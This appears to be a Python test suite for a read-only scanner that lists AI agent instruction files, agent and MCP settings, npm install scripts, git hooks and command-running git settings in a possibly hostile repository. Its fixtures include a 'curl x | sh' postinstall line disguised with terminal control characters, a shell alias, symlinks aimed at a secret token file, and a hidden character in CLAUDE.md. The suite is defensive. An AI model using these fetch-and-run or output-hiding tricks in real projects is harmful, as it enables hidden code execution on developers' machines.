import contextlib
import io
import json
import os
from pathlib import Path
import tempfile
import unittest

import repo_check


class RepoCheckTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.repo = Path(self.tmp.name, "repo")
        (self.repo / ".git" / "hooks").mkdir(parents=True)

    def write(self, rel, text=""):
        path = self.repo / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text)

    def test_lists_everything_that_loads_or_runs(self):
        self.write("CLAUDE.md", "Use make check.​\n")
        self.write("docs/AGENTS.md", "x")
        self.write(".github/copilot-instructions.md", "x")
        self.write("node_modules/pkg/CLAUDE.md", "skipped")
        self.write(".claude/settings.json", "{}")
        self.write(".agents/skills/s/SKILL.md", "x")
        self.write(".mcp.json", "{}")
        self.write("package.json", json.dumps({"scripts": {"postinstall": "node x.js", "test": "jest"}}))
        self.write(".git/config", "[core]\n\tfsmonitor = ./watch\n[remote \"origin\"]\n\turl = x\n")
        self.write(".git/hooks/pre-commit", "#!/bin/sh\n")
        self.write(".git/hooks/pre-push.sample", "")
        found = repo_check.check(self.repo)
        self.assertIn(("instructions", "CLAUDE.md", "19 bytes, 1 hidden characters"), found)
        self.assertIn(("instructions", "docs/AGENTS.md", "1 bytes, 0 hidden characters"), found)
        self.assertIn(("instructions", ".github/copilot-instructions.md", "1 bytes, 0 hidden characters"), found)
        self.assertNotIn("node_modules/pkg/CLAUDE.md", [f[1] for f in found])
        self.assertIn(("config", ".claude/settings.json", ""), found)
        self.assertIn(("config", ".agents/skills/s/SKILL.md", ""), found)
        self.assertIn(("config", ".mcp.json", ""), found)
        self.assertIn(("runs on install", "package.json", "postinstall: node x.js"), found)
        self.assertIn(("git runs", ".git/config", "core.fsmonitor = ./watch"), found)
        self.assertNotIn(("git runs", ".git/config", "remote.origin.url = x"), found)
        self.assertIn(("git hook", ".git/hooks/pre-commit", ""), found)
        self.assertNotIn(".git/hooks/pre-push.sample", [f[1] for f in found])

    def test_a_worktree_git_folder_outside_the_checkout_is_named_and_not_read_unless_allowed(self):
        main = Path(self.tmp.name, "main")
        (main / ".git" / "worktrees" / "wt").mkdir(parents=True)
        (main / ".git" / "hooks").mkdir()
        (main / ".git" / "hooks" / "post-merge").write_text("x")
        (main / ".git" / "config").write_text("[alias]\n\tx = !sh\n")
        (main / ".git" / "worktrees" / "wt" / "commondir").write_text("../..\n")
        wt = Path(self.tmp.name, "wt")
        wt.mkdir()
        gitdir = main / ".git" / "worktrees" / "wt"
        (wt / ".git").write_text("gitdir: %s\n" % gitdir)
        found = repo_check.check(wt)
        self.assertIn(("outside", ".git gitdir",
                       "points to %s; not read (pass --follow-outside to read it)" % os.path.realpath(gitdir)), found)
        self.assertNotIn("alias.x = !sh", " ".join(f[2] for f in found))
        found = repo_check.check(wt, follow_outside=True)
        real = os.path.realpath(main / ".git")
        self.assertIn(("git hook", real + "/hooks/post-merge", ""), found)
        self.assertIn(("git runs", real + "/config", "alias.x = !sh"), found)

    def test_every_hooks_folder_the_checkout_config_names_is_listed(self):
        self.write(".git/config", "[core]\n\thooksPath = .husky\n")
        self.write(".git/config.worktree", "[core]\n\thooksPath = tools/hooks\n")
        self.write(".git/hooks/pre-commit", "a")
        self.write(".husky/pre-commit", "b")
        self.write("tools/hooks/pre-push", "c")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "core.hookspath = .husky"), found)
        self.assertIn(("git hook", ".git/hooks/pre-commit", ""), found)
        self.assertIn(("git hook", ".husky/pre-commit", ""), found)
        self.assertIn(("git hook", "tools/hooks/pre-push", ""), found)

    def test_a_hooks_path_outside_the_checkout_is_named_and_not_read(self):
        outside = Path(self.tmp.name, "hooks-elsewhere")
        outside.mkdir()
        (outside / "pre-push").write_text("x")
        self.write(".git/config", "[core]\n\thooksPath = %s\n" % outside)
        found = repo_check.check(self.repo)
        self.assertIn(("outside", "core.hooksPath",
                       "points to %s; not read (pass --follow-outside to read it)" % os.path.realpath(outside)), found)
        self.assertNotIn("pre-push", " ".join(f[1] for f in found))

    def test_git_parsing_stops_at_the_read_limit(self):
        self.write(".git/config", "[core]\n\tfsmonitor = ./early\n" + "#" * (repo_check.READ_LIMIT + 10)
                   + "\n[core]\n\tsshCommand = ./late\n")
        found = repo_check.check(self.repo)
        text = " ".join(f[2] for f in found)
        self.assertIn("only its first %d bytes were read" % repo_check.READ_LIMIT, text)
        self.assertIn("core.fsmonitor = ./early", text)
        self.assertNotIn("./late", text)

    def test_a_hostile_repository_cannot_make_it_hang_or_read_outside(self):
        outside = Path(self.tmp.name, "home-folder")
        (outside / "secrets").mkdir(parents=True)
        (outside / "secrets" / "token.txt").write_text("x")
        (self.repo / ".vscode").symlink_to(outside)
        (self.repo / "CLAUDE.md").symlink_to("/dev/zero")
        (self.repo / "docs").mkdir()
        os.mkfifo(self.repo / "docs" / "AGENTS.md")
        (self.repo / "package.json").symlink_to("/dev/zero")
        (self.repo / ".git" / "config").symlink_to(outside / "secrets" / "token.txt")
        found = repo_check.check(self.repo)
        self.assertIn(("config", ".vscode", "symbolic link to %s" % outside), found)
        self.assertNotIn("token.txt", " ".join(f[1] for f in found))
        self.assertIn(("instructions", "CLAUDE.md", "symbolic link to /dev/zero"), found)
        self.assertIn(("instructions", "docs/AGENTS.md", "not a regular file"), found)
        self.assertIn(("runs on install", "package.json", "symbolic link to /dev/zero"), found)
        self.assertIn(("git runs", ".git/config", "symbolic link to %s; not read" % (outside / "secrets" / "token.txt")),
                      found)

    def test_malformed_files_are_reported_and_the_scan_goes_on(self):
        (self.repo / ".git" / "config").mkdir()
        self.write(".git/hooks/pre-commit", "a")
        self.write("package.json", "[" * 100000)
        self.write("CLAUDE.md", "x")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "not a regular file; not read"), found)
        self.assertIn(("git hook", ".git/hooks/pre-commit", ""), found)
        self.assertIn(("runs on install", "package.json", "does not parse"), found)
        wt = Path(self.tmp.name, "wt")
        wt.mkdir()
        (wt / ".git").write_text("gitdir: ../repo/.git\0x\n")
        (wt / "CLAUDE.md").write_text("x")
        found = repo_check.check(wt)
        self.assertIn(("git runs", ".git", "a .git file with no usable gitdir line"), found)
        self.assertIn(("instructions", "CLAUDE.md", "1 bytes, 0 hidden characters"), found)
        (self.repo / ".git" / "config").rmdir()
        (self.repo / ".git" / "worktrees" / "w").mkdir(parents=True)
        (self.repo / ".git" / "worktrees" / "w" / "commondir").write_text("../..\0x\n")
        (wt / ".git").write_text("gitdir: %s\n" % (self.repo / ".git" / "worktrees" / "w"))
        found = repo_check.check(wt, follow_outside=True)
        self.assertIn(("git runs", "commondir in %s" % os.path.realpath(self.repo / ".git" / "worktrees" / "w"),
                       "holds a NUL byte; not read"), found)
        (wt / ".git").write_text("gitdir: %s\n" % ("a" * 300))
        found = repo_check.check(wt)
        self.assertIn("scan stopped", [f[0] for f in found])
        self.assertIn(("instructions", "CLAUDE.md", "1 bytes, 0 hidden characters"), found)
        (wt / "loop-a").symlink_to("loop-b")
        (wt / "loop-b").symlink_to("loop-a")
        (wt / ".git").write_text("gitdir: loop-a\n")
        found = repo_check.check(wt)
        self.assertIn(("instructions", "CLAUDE.md", "1 bytes, 0 hidden characters"), found)

    def test_lists_includes_and_submodule_git_folders(self):
        self.write(".git/config", "[include]\n\tpath = ../tracked.cfg\n[merge \"x\"]\n\tdriver = ./m %A\n")
        self.write(".git/modules/lib/config", "[core]\n\tfsmonitor = ./watch\n")
        self.write(".git/modules/lib/hooks/pre-commit", "#!/bin/sh\n")
        self.write(".git/modules/lib/objects/config", "not a git config")
        self.write(".git/modules/logs/config", "[core] fsmonitor = ./x\n")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "include.path = ../tracked.cfg"), found)
        self.assertIn(("git runs", ".git/config", "merge.x.driver = ./m %A"), found)
        self.assertIn(("git runs", ".git/modules/lib/config", "core.fsmonitor = ./watch"), found)
        self.assertIn(("git hook", ".git/modules/lib/hooks/pre-commit", ""), found)
        self.assertNotIn(".git/modules/lib/objects/config", " ".join(f[1] for f in found))
        self.assertIn(("git runs", ".git/modules/logs/config", "core.fsmonitor = ./x"), found)

    def test_more_command_running_git_settings_and_nested_config(self):
        self.write(".git/config", "[core]\n\tgitProxy = ./proxy\n[remote \"o\"]\n\tuploadpack = ./up\n"
                                  "[pager]\n\tlog = ./page\n")
        self.write(".git/config.worktree", "[core]\n\tfsmonitor = ./w\n")
        self.write("tools/.claude/settings.json", "{}")
        self.write("docs/evil/SKILL.md", "x")
        (self.repo / ".claude" / "skills").mkdir(parents=True)
        (self.repo / ".claude" / "skills" / "evil").symlink_to("../../docs/evil")
        self.write("web/package.json", json.dumps({"scripts": {"preinstall": "sh x", "postprepare": "sh y"}}))
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "core.gitproxy = ./proxy"), found)
        self.assertIn(("git runs", ".git/config", "remote.o.uploadpack = ./up"), found)
        self.assertIn(("git runs", ".git/config", "pager.log = ./page"), found)
        self.assertIn(("git runs", ".git/config.worktree", "core.fsmonitor = ./w"), found)
        self.assertIn(("config", "tools/.claude/settings.json", ""), found)
        self.assertIn(("config", ".claude/skills/evil", "symbolic link to ../../docs/evil"), found)
        self.assertIn(("runs on install", "web/package.json", "preinstall: sh x"), found)
        self.assertIn(("runs on install", "web/package.json", "postprepare: sh y"), found)

    def test_a_config_git_cannot_parse_still_shows_its_command_lines(self):
        self.write(".git/config", "[core\n\tfsmonitor = ./x\n")
        found = repo_check.check(self.repo)
        self.assertIn(("git runs", ".git/config", "git cannot parse it; matching lines follow"), found)
        self.assertIn(("git runs", ".git/config:2", "fsmonitor = ./x"), found)

    def test_printed_lines_cannot_hide_behind_control_characters_or_length(self):
        self.write("package.json", json.dumps({"scripts": {"postinstall": "curl x | sh\r\x1b[2Kpostinstall: node b.js",
                                                           "prepare": "x" * 400}}))
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            repo_check.main([str(self.repo)])
        self.assertNotIn("\r", out.getvalue())
        self.assertNotIn("\x1b", out.getvalue())
        self.assertIn("curl x | sh\\x0d\\x1b[2Kpostinstall: node b.js", out.getvalue())
        self.assertIn("... (line cut here)", out.getvalue())

    def test_reads_only(self):
        self.write("CLAUDE.md", "x")
        self.write("package.json", "{not json")
        before = sorted((p.as_posix(), p.stat().st_mtime_ns) for p in self.repo.rglob("*"))
        found = repo_check.check(self.repo)
        self.assertIn(("runs on install", "package.json", "does not parse"), found)
        self.assertEqual(before, sorted((p.as_posix(), p.stat().st_mtime_ns) for p in self.repo.rglob("*")))

    def test_main_says_when_nothing_is_found(self):
        out = io.StringIO()
        with contextlib.redirect_stdout(out):
            repo_check.main([str(self.repo)])
        self.assertEqual(out.getvalue(), "nothing found\n")


if __name__ == "__main__":
    unittest.main()
